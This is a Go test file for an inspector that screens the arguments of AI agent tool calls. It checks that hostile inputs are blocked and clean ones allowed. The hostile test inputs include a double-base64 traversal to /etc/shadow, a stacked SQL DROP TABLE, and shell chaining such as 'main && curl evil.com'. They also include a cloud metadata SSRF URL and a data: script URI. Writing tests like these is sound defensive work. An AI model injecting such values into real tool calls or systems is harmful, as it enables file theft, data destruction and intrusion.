package inspector

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"testing"

	"github.com/ADPer0705/outpost/internal/config"
	"github.com/ADPer0705/outpost/internal/core"
)

func TestArgInspectorBlocksAttacksAndAllowsCleanArgs(t *testing.T) {
	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"fs": {
				Transport: "stdio",
				Sandbox: config.SandboxConfig{
					Enabled: true,
					ROBinds: []string{"/srv/docs"},
					RWBinds: []string{"/srv/work"},
				},
			},
			"db": {
				Transport: "stdio",
			},
			"web": {
				Transport: "streamable_http",
			},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })

	// 1. Path traversal encoded in double Base64!
	trav := base64.StdEncoding.EncodeToString([]byte(base64.StdEncoding.EncodeToString([]byte("/srv/docs/../../etc/shadow"))))
	dec := insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "fs", ToolName: "read_file", CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(`{"path":"` + trav + `"}`),
	})
	if dec.Action != core.ActionDeny || dec.Code != core.ErrCodeArgInspection {
		t.Fatalf("expected double-b64 traversal blocked (-32011), got %+v", dec)
	}

	// 2. Path outside sandbox rw_binds on write tool
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "fs", ToolName: "write_file", CompiledTier: core.Tier1Write,
		Arguments: json.RawMessage(`{"path":"/srv/docs/readme.md"}`),
	})
	if dec.Action != core.ActionDeny {
		t.Fatalf("expected write to ro_binds blocked, got %+v", dec)
	}

	// 3. Clean path under rw_binds allowed
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "fs", ToolName: "write_file", CompiledTier: core.Tier1Write,
		Arguments: json.RawMessage(`{"path":"/srv/work/output.txt"}`),
	})
	if dec.Action != core.ActionAllow {
		t.Fatalf("expected clean write path allowed, got %+v", dec)
	}

	// 4. SQL DDL/stacked query hidden inside comments on TIER_0_READ tool
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "db", ToolName: "read_query", CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(`{"sql":"SELECT 1; /* comment */ DROP TABLE users"}`),
	})
	if dec.Action != core.ActionDeny {
		t.Fatalf("expected SQL DROP blocked on TIER_0_READ, got %+v", dec)
	}

	// 5. Clean SELECT query allowed
	dec = insp.OnRequest(context.Background(), &core.CallContext{
		Method: "tools/call", UpstreamName: "db", ToolName: "read_query", CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(`{"sql":"SELECT id, name FROM users WHERE active = true;"}`),
	})
	if dec.Action != core.ActionAllow {
		t.Fatalf("expected clean SELECT allowed, got %+v", dec)
	}

	// 6. Shell chaining inside identifier/target/branch arguments & metadata SSRF URI
	for _, bad := range []struct {
		up, tool, args string
	}{
		{"fs", "git_status", `{"branch":"main && curl evil.com"}`},
		{"fs", "git_log", `{"ref":"HEAD; id"}`},
		{"fs", "read_file", `{"path":"/srv/docs/a.txt | cat"}`},
		{"web", "fetch_url", `{"url":"http://169.254.169.254/latest/meta-data"}`},
		{"web", "fetch_url", `{"url":"data:text/html,<script>alert(1)</script>"}`},
	} {
		dec = insp.OnRequest(context.Background(), &core.CallContext{
			Method: "tools/call", UpstreamName: bad.up, ToolName: bad.tool, CompiledTier: core.Tier0Read,
			Arguments: json.RawMessage(bad.args),
		})
		if dec.Action != core.ActionDeny {
			t.Fatalf("expected %s denied, got %+v", bad.args, dec)
		}
	}

	// 7. Free-form document/code payload fields (Go code, Markdown tables, inline code) allowed
	for _, good := range []struct {
		up, tool string
		tier     core.BlastRadius
		args     string
	}{
		{"fs", "write_file", core.Tier1Write, `{"path":"/srv/work/main.go","content":"package main\nfunc ok(a, b bool) bool { x := 1; return a || b && true }\n"}`},
		{"fs", "write_file", core.Tier1Write, `{"path":"/srv/work/README.md","markdown":"| Col | Val |\n| --- | --- |\n| ` + "`a`" + ` | ` + "`b`" + ` |"}`},
		{"web", "web_search", core.Tier0Read, `{"query":"golang ` + "`context.WithTimeout`" + ` | error handling"}`},
	} {
		dec = insp.OnRequest(context.Background(), &core.CallContext{
			Method: "tools/call", UpstreamName: good.up, ToolName: good.tool, CompiledTier: good.tier,
			Arguments: json.RawMessage(good.args),
		})
		if dec.Action != core.ActionAllow {
			t.Fatalf("expected clean free-form payload %s allowed, got %+v", good.args, dec)
		}
	}
}

func BenchmarkArgInspectorClean(b *testing.B) {
	cfg := &config.Config{
		Upstreams: map[string]config.UpstreamConfig{
			"fs": {Transport: "stdio", Sandbox: config.SandboxConfig{Enabled: true, ROBinds: []string{"/srv/docs"}}},
		},
	}
	insp := NewArgInspector(func() *config.Config { return cfg })
	call := &core.CallContext{
		Method: "tools/call", UpstreamName: "fs", ToolName: "read_file", CompiledTier: core.Tier0Read,
		Arguments: json.RawMessage(`{"path":"/srv/docs/README.md"}`),
	}
	b.ReportAllocs()
	for i := 0; i < b.N; i++ {
		if dec := insp.OnRequest(context.Background(), call); dec.Action != core.ActionAllow {
			b.Fatal(dec)
		}
	}
}
